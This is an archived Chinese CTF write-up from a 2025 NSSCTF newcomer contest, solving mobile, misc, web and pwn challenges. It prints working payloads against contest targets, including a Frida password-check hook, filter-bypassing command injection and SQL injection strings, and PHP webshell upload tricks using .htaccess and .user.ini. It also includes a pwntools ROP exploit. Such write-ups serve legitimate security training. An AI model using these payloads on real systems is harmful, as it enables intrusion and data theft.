---
title: 2025SWPU-NSSCTF
author: Meiyouqian
blog_name: 玫幽倩的小博客
blog_url: https://mei-you-qian.github.io/
source_url: https://mei-you-qian.github.io/2025/11/02/2025NSSCTF
published_at: '2025-11-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 电子取证
- Web安全
- Pwn
- Reverse
- Writeup
- Hexo
- Crypto
- Misc
- Mobile
- Web
- 新生赛
summary: MobileNSSCTF2025入门题目-APK基础理解 就跟着教程找这个mainactivity即可 直接把apk后缀改成zip，去res/drawable查看 第三段直接写这边了都 第四段说是在lib文件夹里看.so文件，然后用ida反编译，我反编译没看见，看了看十六进制，发现了flag4后边有三个感叹号，没想到真...
license: 版权归原作者所有
content_hash: sha256:5d5975077f5733b90c2be93a9ed81e20b47e6f4fb9e41416c26bfe15819f9c01
---

> **原文标题**：2025SWPU-NSSCTF
> **作者 / 博客**：Meiyouqian（[玫幽倩的小博客](https://mei-you-qian.github.io/)）
> **原文链接**：<https://mei-you-qian.github.io/2025/11/02/2025NSSCTF>
> **发布日期**：2025-11-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Mobile

## NSSCTF2025入门题目-APK基础理解

![](./images/01.webp)

![](./images/02.webp)

就跟着教程找这个mainactivity即可

![](./images/03.webp)

![](./images/04.webp)

直接把apk后缀改成zip，去res/drawable查看

![](./images/05.webp)

![](./images/06.webp)

第三段直接写这边了都

![](./images/07.webp)

![](./images/08.png)

第四段说是在lib文件夹里看.so文件，然后用ida反编译，我反编译没看见，看了看十六进制，发现了flag4后边有三个感叹号，没想到真是

![](./images/09.webp)

所以答案是NSSCTF{you_are_so_smart!!!}

## NSSCTF2025入门题目-凯撒加密

![](./images/10.webp)

直接打开jadx

![](./images/11.webp)

![](./images/12.webp)

然后就可以看见这一串

base64后发现是个偏移3的凯撒

解得flag

## NSSCTF2025入门题目-So层加密

![](./images/13.webp)

![](./images/14.webp)

我们可以直接把apk的后缀改为zip来查看配置文件

在lib目录下可以看到所谓的.so文件

在ida打开

![](./images/15.webp)

大概能看到是base64加密

但是不知道密文，找一下

![](./images/16.webp)

知道了base64，可以尝试搜一下=，直接就看见了

![](./images/17.webp)

有点问题，怀疑换表了

![](./images/18.webp)

也是根据特性就能找到了

![](./images/19.webp)

得到flag

NSSCTF{Summer_Pockets_sorakado_ao_kawaii}

## NSSCTF2025入门题目-frida

![](./images/20.webp)

我感觉可能是frida的练习题

雷电APP智能分析是自带frida的

![](./images/21.webp)

密码正确的话请我吃芭菲，所以我们要填密码

![](./images/22.webp)

审计MainActivity，可以看到这边有check环节

![](./images/23.png)

只要this($0.checkPassword(input))是1就好了，就可以直接得到flag

围绕这个我们可以编写frida框架下的脚本

```
Java.perform(function() {
var MainActivity = Java.use(“com.togakushi.touko.MainActivity”);

MainActivity.checkPassword.implementation = function(input) {
    return true;
};
});
```

其实就是先Java.use动态抓取，然后后边再替换`MainActivity`类中 `checkPassword`方法的原始实现。将自定义的 JavaScript 函数赋值给 `.implementation`属性，这样当 App 调用原始的 `checkPassword`方法时，会转而执行你定义的true

直接执行即可

![](./images/24.webp)

不管填什么都会出的

NSSCTF{Togakushi_Touko_Sabbat_of_the_Witch}

## NSSCTF2025入门题目-so与java的交互

![](./images/25.webp)

so和java的交互，之前是直接的so，是直接变成zip然后看lib文件夹下的so文件而已，ez

这一题明显会难不少

![](./images/26.webp)

![](./images/27.webp)

先定位主函数MainActivity

![](./images/28.webp)

这边需要这个为1

后边两个参数我找到了

KEY = “misakikawaii”

TARGET_CIPHER_HEX = “5b3beeb92039c4376ec8b0212ad57d52937c6d197b2fd4c001e2fa7cde4b81f93f1e520808”

剩下第一个参数是input

![](./images/29.webp)

所以我们只需要找到这个函数是什么内容即可

![](./images/30.webp)

似乎在native本地，会在misaki的so文件里找

那我们也去找

![](./images/31.webp)

直接搜索这个函数，看见了右边一大片

主要就是先把jstring改成c++的，主要是a3，a4，a5这三个参数

然后去处理每个变量，再矢量化

大概知道了，再审计一下

![](./images/32.webp)

大概看懂了，是把input和key进行rc4加密然后和第三个比较

也就是说我只需要将密文和key进行rc4解密即可

直接填入脚本

![](./images/33.webp)

成功得到flag

![](./images/34.webp)

NSSCTF{Flying_Circus_Tobisawa_Misaki}

![](./images/35.webp)

正确

（Mobile也ak了，nss的题目也挺好玩的（））

# Misc

## gif好像有点大

gif除了放在stegslove一帧帧看我也不知道还能咋出了

![](./images/36.webp)

看见了二维码，扫一下即可

## 签到

![](./images/37.webp)

![](./images/38.webp)

是一个emoji加密，钥匙是题目里的GAME（我实在是找不到这种工具，这个原来的已经404了）

解得

![](./images/39.webp)

## 喜欢我的压缩包么 (初级)

![](./images/40.webp)

![](./images/41.webp)

一看就是6位数字弱口令爆破，放到ARCHPR看看

直接解得密码是114514

![](./images/42.webp)

这边看见答案了（这个比赛好多别人的题目））

## 这羽毛球怎么只有一半啊（恼 (初级)

![](./images/43.webp)

一看就像是改了图片长度，不然干嘛说下半身

![](./images/44.webp)

甚至于你无法直接复制粘贴到yuque

或者放到tweakpng里，会报错

![](./images/45.webp)

也是提示

改了之后就可以看见答案了

![](./images/46.webp)

即得LitCTF{Fl4g_0fcourse!}

## where_is_here

![](./images/47.webp)

没给文件类型，放到winhex里看看

发现文件头尾都是png文件格式，且没有隐藏的痕迹

![](./images/48.webp)

就是很标准的一张图，没啥线索

放入识图，最后锁定有些类似这个

![](./images/49.webp)

![](./images/50.webp)

确定

（其实这些题都出过了啊，本来就是onist题，我在别人的wp上直接onist，很合理吧（我不行了））

## New MISC

![](./images/51.webp)

打开是个pdf啊，很明显应该是pdf隐写，但完全没有思路，只能上网搜搜了

发现了很好用的软件，[链接](https://blog.csdn.net/Aluxian_/article/details/134199663)

![](./images/52.webp)

原理如下

![](./images/53.webp)

![](./images/54.webp)

一步步走下来即可

![](./images/55.webp)

得到答案NSSCTF{verY_g00d_YoU_f0und_th1s}

突然多了很多misc，来玩玩

## 最简单的misc

![](./images/56.webp)

扔随波逐流里一看什么都没有，要说简单的话应该也只有lsb隐写了

![](./images/57.webp)

不出意料，搞出来了个png格式的，我们直接保存为png

![](./images/58.webp)

得到了个二维码，一扫就出了，真简单

## jwt

### 问1

![](./images/59.webp)

这题都叫jwt了，肯定jwt啊（？）

当然认真点我们直接追踪HTTP流，然后搜索token，base64一下就能看见认证类型

![](./images/60.webp)

![](./images/61.webp)

确实是jwt好吧

### 问2

![](./images/62.webp)

问这个id和username

![](./images/63.webp)

就在上一题后边

NSSCTF{10086#admin}

发现不对

怀疑是后边更改过，直接拉到最后，就看见了id变成了10087

![](./images/64.webp)

### 问3

![](./images/65.webp)

我猜是root，没想到直接就对了，我附件都没下呢还做这题的时候

![](./images/66.webp)

查看command为whoami的时候即可，确实是root

### 问4

![](./images/67.webp)

![](./images/68.webp)

全放到这个1.c了

所以答案为NSSCTF{1.c}

### 问5

![](./images/69.webp)

![](./images/70.png)

![](./images/71.webp)

分析的时候可以看到这边一直在围绕这个so文件操纵，编译恶意内容，因此这题答案就是

NSSCTF{looter.so}

## 网站取证_1

![](./images/72.webp)

都不用怎么找，直接被火绒逮捕了

![](./images/73.webp)

然后提取出来打开来看看

![](./images/74.webp)

这么简单的一句话木马吗

答案直接出来了NSSCTF{lanmaobei666}

## NetWork

![](./images/75.webp)

这边打开来

![](./images/76.webp)

可以看到都是这样子的内容，63，127等等，我一开始其实以为是RGB转图片，结果不是，转出来是一坨

最后是看了WP才知道原来是IP的原始TTL数据

![](./images/77.webp)

这也蛮炸裂的，似乎是和network相关吧

![](./images/78.webp)

将这几个高频数字分别按大小排到二进制二位的四个可能，然后排成二进制，转化为十六进制编成文档

是个压缩包

![](./images/79.webp)

是个加密压缩包

![](./images/80.webp)

怀疑是伪加密，直接解开

![](./images/81.webp)

一大串，似乎是base64

扔到cyberchef看看

近三十轮解码，太吓人了，但是一直点魔法棒就会自动帮忙解码了

![](./images/82.webp)

得到flag{189ff9e5b743ae95f940a6ccc6dbd9ab}

# Web

## ez_ez_php

![](./images/83.webp)

![](./images/84.webp)

![](./images/85.webp)

![](./images/86.webp)

![](./images/87.webp)

## gift_F12

![](./images/88.webp)

![](./images/89.webp)

![](./images/90.webp)

## jicao

![](./images/91.webp)

![](./images/92.webp)

![](./images/93.webp)

NSSCTF{ee537b62-df13-4c25-865c-5bc13bcfb764}

## Do_you_know_http

![](./images/94.webp)

![](./images/95.webp)

先抓包，然后放到repeater

![](./images/96.webp)

一开始说success，后来发现还有个a.php

直接改,又显示说ip不对，而且location也变了，要用fakeip

![](./images/97.webp)

X-Forwarded-For: 127.0.0.1搞好了

直接出答案

NSSCTF{de3298be-411a-4aef-8a96-1f6909b87c80}

## 导弹迷踪

![](./images/98.webp)

![](./images/99.webp)

![](./images/100.webp)

这个很好玩啊，而且很简单（开着右边的检查栏会更简单），两条命直接通关了，答案就是NSSCTF{y0u_w1n_th1s_!!!}

在源代码的/src文件处可以找到game.js文件，这边直接就写到了flag

![](./images/101.webp)

## WebFTP

![](./images/102.webp)

![](./images/103.webp)

打开来是这个界面，找半天没在源码找到相关的用户名和密码

在GitHub能搜到超级管理员的账密是admin和admin888

![](./images/104.webp)

打开来长这样子，可以看到有phpinfo.php文件，直接打开就能看见了

![](./images/105.webp)

NSSCTF{ef6cfcef-d5c3-41ba-9758-f6a9dc1d17c}

这边注意也可以直接用PHP文件包含漏洞(利用phpinfo)做出来

![](./images/106.webp)

![](./images/107.webp)

## babyRCE

![](./images/108.webp)

为什么这边放了moeCTF的github（？），或许是因为这是moeCTF的题目

先了解一下什么是RCE吧

![](./images/109.webp)

总而言之是因为输入端对用户的过滤不严格导致的严重问题，由此可以远程使用cmd等命令

![](./images/110.webp)

而注意到这道题过滤了很多字符不能用，甚至过滤了空格，但ls还能用

![](./images/111.webp)

那flag.php就在当前目录了,直接cat就好了

想肯定是想写cat flag.php,但是cat和空格都被过滤了，只能想方法绕过去，只能用ifs绕过空格了

加入?rce=ca\t${IFS}fl\ag.php(这俩反斜杠加哪都一样，把这俩单词劈开来就行了)

搞好了还没有，原来在源代码

![](./images/112.webp)

所以答案为

## finalrce

![](./images/113.webp)

![](./images/114.webp)

依旧rce奥，就是这次rce变成url了，过滤了一堆玩意，既然说是url过滤，自然想到url编码

ls被过滤了，那我自然想写的是?url=l\s，反正\是没被过滤的

但是似乎不太行

![](./images/115.webp)

明显没能输出

注意到这边有一串exec（）代码

![](./images/116.webp)

因此主要是由于exec（）函数，执行$url的命令，因此一直无法回显出我需要的ls内容

我们必须另辟蹊径得到ls的内容，这边可以使用tee命令，tee命令会用于读取标准输入的数据，并将其内容输出成文件。tee指令会从标准输入设备读取数据，将其内容输出到标准输出设备，同时保存成文件。

所以这边构造的命令应该是/?url=l\s / |tee 1.txt，然后打开1.txt看

![](./images/117.webp)

这边可以看到计划通，打开了ls，但是有俩奇奇怪怪的玩意，逐一cat即可

/?url=ca\t /a_here_is_a_f1ag |tee 2.txt

![](./images/118.webp)

明显不是这个，是下边这个，但是一定要注意这边la也是过滤的

/?url=ca\t /flllll\aaaaaaggggggg |tee 3.txt

![](./images/119.webp)

来了NSSCTF{d284e04d-7962-4218-a6bf-93c2872309e4}

## PseudoProtocols

![](./images/120.webp)

这题叫伪协议，应该就顾名思义了

![](./images/121.webp)

![](./images/122.webp)

因此我们可以尝试利用filter协议读文件，根据这个思路/index.php?wllm=php://filter/read=convert.base64-encode/resource=hint.php

![](./images/123.webp)

直接就成功得到了base64编码的内容

![](./images/124.webp)

又得到一串叫我们打开这个php，同理/index.php?wllm=php://filter/read=convert.base64-encode/resource=test2222222222222.php

![](./images/125.webp)

更长了

![](./images/126.webp)

解得一段php内容，代码分析：

1. 设置最大执行时间为180秒：ini_set(“max_execution_time”, “180”);
2. 显示当前文件的源代码：show_source(**FILE**);
3. 包含’flag.php’文件：include(‘flag.php’); 这里应该定义了$flag变量。
4. 获取GET参数’a’：

   ![image](./images/127.svg)

   _GET[“a”];
5. 如果参数’a’存在，并且从’a’指定的文件中读取的内容等于字符串’I want flag’，则输出”success”和$flag。

重点在于这句if(isset($a)&&(file_get_contents($a,’r’)) === ‘I want flag’)

显然是要我们输入一个值为“*I want flag*”的a

那就用到data：//

![](./images/128.webp)

这边在原来的基础上加装/test2222222222222.php?a=data://text/plain,I want flag

直接在需要a的php文件上修改

![](./images/129.webp)

可算是看见答案了

## easyupload1.0

![](./images/130.webp)

![](./images/131.webp)

开始是这个界面

![](./images/132.webp)

应该是要利用文件上传漏洞

![](./images/133.webp)

利用php一句话木马

![](./images/134.webp)

但是这道题上传的必须是jpg文件，那我们就先写成.jpg，抓包后改为.php

![](./images/135.webp)

这边改为.php发送过去，把r00ts放进去

![](./images/136.webp)

使用antsword连接，看见了我放进去的.php文件

![](./images/137.webp)

![](./images/138.webp)

找一下能找到flag.php

![](./images/139.webp)

但是这个不是答案，是假的

![](./images/140.webp)

考虑用phpinfo找，传参r00ts=phpinfo();

![](./images/141.webp)

成功进入界面

![](./images/142.webp)

位置都和昨天的一模一样，都在Environment，其实ctrl+f直接找也行

NSSCTF{4cd7a000-f98f-4e0a-acb2-ad1b3eb16862}

## easyupload2.0

![](./images/143.webp)

跟上题一样试试看

![](./images/144.webp)

好吧php不行，试试看别的

![](./images/145.webp)

phtml可以，那就跟上题一模一样了啊，antsword连接看看

![](./images/146.webp)

老位置，这次是对的了

NSSCTF{ad6e84d2-3fe1-41b8-aa7e-9f0d8a4f03d9}

## easyupload3.0

![](./images/147.webp)

![](./images/148.webp)

和前两题也是一模一样了

![](./images/149.webp)

果然，这次连phtml也禁掉了

![](./images/150.webp)

注意到源代码里有给提示，那我们应该就是要和某些文件打配合

我们可以尝试在前边写一个BM

![](./images/151.webp)

![](./images/152.webp)

注意到这边htaccess文件没被过滤

htaccess文件，简单说就是可以通过这个文件，可以帮我们实现网页页面重定向，改变文件名，目录的访问等。而对于htaccess文件的内容，只要符合php编码规则即可

开始编写.htaccess文件（注意文件名无前缀直接为.htaccess）

![](./images/153.png)

`<font style="color:rgb(77, 77, 77);">SetHandler application/x-httpd-php</font>`的意思是设置当前目录所有文件都使用php解析，那么无论上传任何文件，只要符合php语言代码规范，就会被当做PHP执行

再传入刚刚的一句话木马即可

![](./images/154.webp)

已经被转化为.php文件执行了,然后我就能用这个密码进来了

![](./images/155.webp)

找到了NSSCTF{fb7d4195-1974-4b23-8813-e1b66820a0dc}

## caidao

![](./images/156.webp)

![](./images/157.webp)

这么大张直接放上边了，密码是wllm嗷

![](./images/158.webp)

蚁剑连上

![](./images/159.webp)

这边直接就看见了，还是这种好，隔壁moe的第十二章我还是没找到，这平台现在还关门了，真是的

![](./images/160.webp)

NSSCTF{a00dd1cc-67e5-4a9b-9689-4c60b735ea55}

## easy_sql

![](./images/161.webp)

![](./images/162.webp)

杰哥都来了，参数是wllm

![](./images/163.webp)

![](./images/164.webp)

3行4不行，所以我们确定了有三列

![](./images/165.webp)

看看，所以第二列是name，第三列是password

输入database看看有啥库

（我发现我对sql语句了解太太太浅了）

![](./images/166.webp)

就这个，那看看这个里边有啥

![](./images/167.webp)

![](./images/168.webp)

group_concat(column_name) from information_schema.columns where table_schema=’test_db’–+

group_concat(column_name) from information_schema.columns where table_schema=’users’–+

分别试试看里边有啥字段

![](./images/169.webp)

在test_tb里 ?wllm=-1’ union select 1,2,flag from test_tb –+

提取一下这个flag

![](./images/170.webp)

得到flag：NSSCTF{335ff566-3d69-4555-b3ca-a4047da1d6bc}

## sql

![](./images/171.webp)

还是一题sql注入题目，点开来与上题一致，甚至参数也还是wllm

我们尝试?wllm=1’ order by 3–+看看有几列，但是失败了，显示非法操作

![](./images/172.webp)

或许是需要绕过WAF对某些内容的过滤

![](./images/173.webp)

尝试过滤，尝试过滤了空格和注释符

发现成功了

?wllm=1’/**/ORDER/**/BY/**/3%23

先用1‘单引号闭合，允许我们在外边编写恶意代码

而后用/**/替代空格，还是用order by 3查看列数

最后用%23，也就是#替代–注释符，这边#应该也被过滤了，直接写失败了，还是用utf-8绕过才行

![](./images/174.webp)

尝试4失败了，也就是说还是就3列

还是跟之前一样的步骤，然而这次

?wllm=1’/**/UNION/**/SELECT/**/1,2,3%23无回显

然而在多次尝试后发现这边仅仅是过滤了一开始的1’而已将`1'`识别为了潜在的SQL注入模式并阻止了它

这边只要改为2’即可

![](./images/175.webp)

定位成功，是后边俩输出，顺序也可知

![](./images/176.webp)

显示出来了用户和数据库名字，我们打开这个database看看

?wllm=2’union/**/select/**/1,2,group_concat(table_name)/**/from/**/information_schema.tables/**/where/**/table_schema=’test_db’%23

经典依旧失败，又显示错误来了

老老实实测试一遍吧

?wllm=1 –正常

?wllm=1’ – 报错

?wllm=1’%23 – 正常

?wllm=-1’or 1=1%23 报错

好最后测试出来刚刚漏了个=应该绕过为like

?wllm=2’union/**/select/**/1,2,group_concat(table_name)/**/from/**/information_schema.tables/**/where/**/table_schema/**/like/**/‘test_db’%23

![](./images/177.webp)

查表得到如上

查完表查列

?wllm=2’union/**/select/**/1,2,group_concat(column_name)/**/from/**/information_schema.columns/**/where/**/table_schema/**/like/**/‘test_db’%23

![](./images/178.webp)

找到flag位置，读取一下这个flag内容

?wllm=-1’union/**/select/**/1,2,group_concat(flag)/**/from/**/test_db.LTLT_flag%23

![](./images/179.webp)

很明显flag不完整，似乎是位数不够，那我们只能靠截断绕过，多次读取得到最终的flag

在尝试后发现：substr，right，REVERSE 都被过滤了，那我们只能使用mid绕过，由于刚刚看这个NSS可以看到每次只能读20个

注意mid的语法：mid(str, pos, len):

str：拼接好的字符串整体名字

pos：从第pos个字符开始读

len：读len个

那咱只能多读几次看看了

?wllm=-1’union/**/select/**/1,2,mid(group_concat(flag),20,20)/**/from/**/test_db.LTLT_flag%23

读一下第20到39的内容，第一个是f，与上文拼接，合理

![](./images/180.webp)

?wllm=-1’union/**/select/**/1,2,mid(group_concat(flag),40,40)/**/from/**/test_db.LTLT_flag%23

读一下40到59，直接读完了都，后边空了

![](./images/181.webp)

读了三次读完了，flag为NSSCTF{f869194b-0b1f-47c0-81e4-95746ed29e86}

（感慨一下这边做题有很大的问题，对于web题目还是做得少，不熟练，不懂一开始就要查过滤等行为，要不是这题跟之前那个一样流程估计我连流程也不知道，还是太缺训练了，对于mysql语法也了解太浅）

## Ping Ping Ping

![](./images/182.webp)

![](./images/183.webp)

尝试了一下，真的是在ping别的网站啊？

![](./images/184.webp)

![](./images/185.webp)

尝试带&和空格不行，但是尝试后发现；和||是可以的

那我们直接构造bjut.edu.cn;ls

![](./images/186.webp)

可以看到我们flag.php

bjut.edu.cn;cat$IFSflag.php(避开空格)

![](./images/187.webp)

好吧flag也被搞掉了

![](./images/188.webp)

尝试？结果问号也被过滤了

![](./images/189.webp)

好吧*也被过滤了

![](./images/190.webp)

[]也被过滤了

![](./images/191.webp)

输入cat$IFS$9看看过滤了点啥

真的是过滤了一大堆

我们采取赋值变量的方式做，在原来的基础上加一条z=g;

bjut.edu.cn;z=g;cat$IFS$9fla$z.php

![](./images/192.webp)

?还没有

看源代码即可

![](./images/193.webp)

flag = NSSCTF{38c4507f-b831-42d1-aebe-f717a117fb0c}

## 奇妙的MD5

![](./images/194.webp)

![](./images/195.webp)

要我输入一个奇妙的字符串，这我哪里知道

搜了才知道是这个ffifdyop

![](./images/196.webp)

进入下一页面

![](./images/197.webp)

发现了这个内容，要输入俩不一样内容的md5一样的东西

这个很常见了，经常遇到?x=QNKCDZO&y=240610708

![](./images/198.webp)

GET传入后可以看见最后一题的内容，进入

![](./images/199.webp)

还是在考绕过参数是wqh和dsy这俩数组

需要这两个数组内容不一样然后md5一样

关键点在于：当 `md5()` 函数的参数是数组时，PHP 会先将数组转换为字符串，再计算哈希。而 PHP 中数组转换为字符串的规则是固定输出 `"Array"`（无论数组内容如何）。

所以这边不管是写post传入 wqh[]=1&dsy[]=2，或者 wqh[]=5&dsy[]=6都一样

![](./images/200.webp)

输入多少数字都一样，反正都是Array的比较

所以flag为NSSCTF{5100c945-c311-45bd-9a8b-ca69f785464d}

## babyphp

![](./images/201.webp)

![](./images/202.webp)

朴实无华php

先看第一层if

要求a存在，不含数字但整数部分为1

![](./images/203.webp)

这边intval的语法如图

![](./images/204.webp)

从这边也可以看到，我们输入数组就是了

a[]=1

![](./images/205.webp)

成功度过第一层

来看第二层

![](./images/206.webp)

要求b1不等于b2，但是这俩的md5一样

这不就上一题吗b1=QNKCDZO&b2=240610708

![](./images/207.webp)

哦不对，这边是三个等号，要求连类型也一样

我们学习上边的，填俩数组好了

b1[]=1&b2[]=2

![](./images/208.webp)

成功第三层

![](./images/209.webp)

要求c1c2不等但md5相等且均为字符串形式

这边利用的是0e开头的数在弱判断下都为0这个点

:::info
QLTHNDT
0e405967825401955372549139051580

QNKCDZO
0e830400451993494058024219903391

s878926199a
0e545993274517709034328855841020

:::

这些都是md5为0e开头的值

所以&c1=QLTHNDT&c2=QNKCDZO

![](./images/210.webp)

post最终内容为a[]=1&b1[]=1&b2[]=2&c1=QLTHNDT&c2=QNKCDZO

最后NSSCTF{93e6fc0e-f080-441d-a0ee-e179f87fcaa0}

## ez_SSTI

![](./images/211.webp)

![](./images/212.webp)

fenjing焚靖是一个针对CTF比赛中Jinja SSTI绕过WAF的全自动脚本，可以自动攻击给定的网站或接口。

[链接](https://blog.csdn.net/m0_61155226/article/details/131671131)（安装教程）

在对应目录（G:\tools\Fenjing-0.8.1\Fenjing-0.8.1）CMD : vv_fenjing\Scripts\activate.bat

![](./images/213.webp)

![](./images/214.webp)

具体使用方法如上，我们这边启动web页面

vv_fenjing\Scripts\activate.bat

python -m fenjing webui

![](./images/215.webp)

![](./images/216.webp)

![](./images/217.webp)

界面很简洁

![](./images/218.webp)

直接输入就可以自动一把梭处payload了

![](./images/219.webp)

直接cat flag

![](./images/220.webp)

NSSCTF{adadasdasd}

![](./images/221.webp)

我去那个是假答案

输入ls -la发现真答案在前边的地方

无语了

## 高亮主题（划掉）背景查看器

![](./images/222.webp)

![](./images/223.webp)

几个主题看下来代码内容并无改变，似乎与这个。。关系不大？

上边显示GET，url，但是传什么都没啥反应

![](./images/224.webp)

但是打开检查hackbar后直接发现了存在POST的参数为theme

这边就可以用../目录遍历漏洞了

直接输入../flag，发现输出如下

![](./images/225.webp)

说明themes/../flag存在flag

但是再写了几个../又一直在报错

![](./images/226.webp)

那我们直接一口气多查几个试试看，通过路径简化规则，保留有效部分，最后就会落到我们需要的flag内容

最后其实发现四个就够了

![](./images/227.webp)

显示如上，这或许意味着我们在做目录遍历的时候可以找找有没有参数然后多遍历一些，应该也与此处有无路径简化规则有关

NSSCTF{8f27457e-829d-4cee-a876-fd1ef355b134}

## hardrce

![](./images/228.webp)

![](./images/229.webp)

是一道php题目，可以看到这边直接eval了参数wllm，所以是可以绕过之后直接执行指令的

不能用字母，那就只能想办法绕过了，注意到这些符号没有禁用%，可以用url，~也没过滤，用url取反

url编码取反绕过 ：就是我们将php代码url编码后取反，我们传入参数后服务端进行url解码，这时由于取反后，会url解码成不可打印字符，这样我们就会绕过。

构造参数

php -r “echo urlencode(~’system’);”

php -r “echo urlencode(~’ls /‘);”

![](./images/230.webp)

所以?wllm=(~~%8c%86%8c%8b%9a%92)(~~%93%8c%df%d0);

![](./images/231.webp)

显示如下，那我们直接system（cat flllllaaaaaaggggggg)；即可

还是一样

php -r “echo urlencode(~’cat /flllllaaaaaaggggggg’);”

![](./images/232.png)

?wllm=(~~%8c%86%8c%8b%9a%92)(~~%9C%9E%8B%DF%D0%99%93%93%93%93%93%9E%9E%9E%9E%9E%9E%98%98%98%98%98%98%98);

![](./images/233.webp)

ok，得到flag

NSSCTF{8d82aced-d76c-44d5-8603-3a1bdf1a5a6a}

## 看看ip

![](./images/234.webp)

![](./images/235.webp)

![](./images/236.webp)

老搞英文，看不懂啊真是

主要应该是利用我的公共ip进行

那我修改自己的ip地址呢？

尝试X-Forwarde-For: 127.0.0.1

![](./images/237.webp)

真的就直接变成127.0.0.1了，改什么就是什么了，但是不知道怎么样才能执行

那咱继续就是了

X-Forwarded-For: &lbrace;&lbrace;system(“ls /”)&rbrace;&rbrace;

X-Forwarded-For: &lbrace;&lbrace;system(“cat /flag”)&rbrace;&rbrace;

![](./images/238.webp)

（这边存疑是不知道为什么需要输入{{}}框住之后才能执行system函数）

## 怎么多了个没用的php文件

![](./images/239.webp)

我怀疑跟这个notion.php有关但是直接看看不见

结合文件上传形式，应该是要想办法传入php的一句话木马

估计后边蚁剑之后flag就藏在notion.php这里边，可以注意一下

尝试能否直接上传php文件

![](./images/240.webp)

发现上传失败

![](./images/241.webp)

而png文件可以成功上传

我们构造一个php @eval($_POST['cmd']);phpinfo();?的png文件，试试能否上传

![](./images/242.webp)

上传成功，那我们可以直接蚁剑了

![](./images/243.webp)

提示失败，也就是说没那么简单

明显是未被解析运行，这边就需要我们再传入一个.user.ini的文件充当配置文件

![](./images/244.webp)

利用这个配置文件我们才能构造后门，将刚刚上传的png文件解析运行

因此我们构造一个.user.ini文件，内容为：auto_prepend_file = 1.png即可

![](./images/245.webp)

![](./images/246.webp)

结果报了一堆错？？

其实这边就是跟题目里的notion有关了

网址该连的是notion，传在了那个地方

![](./images/247.webp)

![](./images/248.webp)

如图，是这样子的

![](./images/249.webp)

这个时候回到根目录即可看见flag

这边打开即可得到flag

![](./images/250.webp)

## UploadBaby

![](./images/251.webp)

根据题目提示这题似乎是不同意上传word马的，但是需要上传，似乎应该是以绕过的方式进行

![](./images/252.webp)

跟刚刚那题一模一样

![](./images/253.webp)

要我传一个jpg

那我就刚刚那样子上传好了

![](./images/254.webp)

上传完之后不执行，我们抓包改成php文件

![](./images/255.webp)

这样一来就运行了，那我们直接访问下方网址即可

<http://node6.anna.nssctf.cn:25231/uploads/1.php>

蚁剑连一下

![](./images/256.webp)

依旧根目录flag

NSSCTF{d160d1b6-9a3e-4d30-ab72-496497978159}

解得

## ez_sql

![](./images/257.webp)

![](./images/258.webp)

肯定是sql注入的web题

相对安全

![](./images/259.webp)

那肯定是POST，我们随便输入就可以看到俩假的flag

但输入nss=1 and 2的话就没有了内容，说明有东西被过滤了

nss=1/**/and/**/2

尝试后发现是空格被过滤了，我们需要用/**/绕过

![](./images/260.webp)

先判断字段，3正常，4报错，所以是3

接下来爆数据库名

nss=2’ union/**/select/**/1,database(),3#

但是失败了

尝试后发现是union被过滤了

双写绕过

nss=2’ uunionnion/**/select/**/1,database(),3#

![](./images/261.webp)

看见了数据库名字

继续爆nss=2’ uunionnion/**/select/**/1,database(),group_concat(schema_name)/**/from/**/infoorrmation_schema.schemata#

![](./images/262.webp)

nss=2’ uunionnion/**/select/**/1,database(),group_concat(column_name)/**/from/**/infoorrmation_schema.columns/**/where/**/table_schema=’NSS_db’/**/aandnd/**/table_name=’NSS_tb’#

![](./images/263.webp)

找到了flag所在地

nss=2’ ununionion/**/select/**/1,Secr3t,flll444g/**/from/**/NSS_tb#

![](./images/264.webp)

得到flag，在secrets里

# pwn

## Does your nc work?

![](./images/265.webp)

直接虚拟机nc node5.anna.nssctf.cn 25196

![](./images/266.webp)

这边我们先进入根目录，ls列一下，发现有个nss，那我想cat一下，结果不是

那继续cd进去nss目录，看见ctf想继续cat，结果又不是

最后打开ctf目录才是，答案为NSSCTF{4e2ebb16-becf-492a-a3cb-208e5d458076}

## gift_pwn

![](./images/267.webp)

nc node4.anna.nssctf.cn 28348

输入虚拟机然后就没动静了，那没办法只能开ida看看了

![](./images/268.webp)

可以看到这边vuln存在有栈溢出的漏洞，因为显然buf只能存储16字节的数据，但是read函数允许读取100个字节以内的数据，因此很容易栈溢出。我们可以通过溢出的部分来执行任意代码

![](./images/269.png)

这边可以看到还有/bin/sh，点开来看看

![](./images/270.webp)

这边可以看到/bin/sh开始于4005B6

![](./images/271.webp)

所以构造这样子的payload即可

![](./images/272.webp)

![](./images/273.webp)

直接ls发现flag然后cat即可

NSSCTF{2ef7ead1-9abc-4d8e-bce4-87ecfebe3453}

## 口算题卡

![](./images/274.webp)

这网站登不上，只能nc了nc node4.anna.nssctf.cn 28790

![](./images/275.webp)

不是这比赛怎么全是litctf（欺负我上次lit没去比是吧）

做了几道发现没啥用，再做几道试试看

![](./images/276.webp)

怪好玩的，但这样子不知道什么时候是个头，必须写一个代码循环完成计算工作，直到出现答案

![](./images/277.webp)

每行自动计算，最后得到如下结果

![](./images/278.webp)

答案如上

## Where_is_shell

![](./images/279.webp)

保护：

![](./images/280.webp)

先die看看

![](./images/281.webp)

64位Linux，注意payload用p64封装

![](./images/282.webp)

这边可以看到这个read函数能写56个

![](./images/283.png)

但是buf搞0x10+8就溢出了

![](./images/284.webp)

我们搞这个64位传参

这边可以看到我们system的参数是不对的，我们需要用pop把bin_sh给谈到rdi里，然后system这个bin_sh
这边我们需要这个rdi和ret的地址，我们利用代码

ROPgadget –binary “shell” –only “pop|ret”

![](./images/285.webp)

这边即可得到

rdi = 0x04005e3

ret = 0x0400416

接下来传参给system即可

![](./images/286.png)

哦？没有/bin/sh啊，但是保护开了NX，我们用不了shellcode

但是搜sh是可以搜到的（也是正好sh可以指向这个/bin/sh）

![](./images/287.png)

next，所以sh的地址不是0x400540，而是0x400541，这应该是唯一的难点了

后边就传参就是了，注意题目和64位需要ret栈对齐

```
from pwn import *
context.log_level = "debug"
io=remote("node4.anna.nssctf.cn",28447)

padding=0x10+8
rdi = 0x04005e3
ret = 0x0400416
system = 0x400430
sh = 0x400541

payload = b"a"*padding +p64(rdi)+p64(sh)+p64(ret)+p64(system)
io.sendline(payload)

io.interactive()
```

![](./images/288.webp)

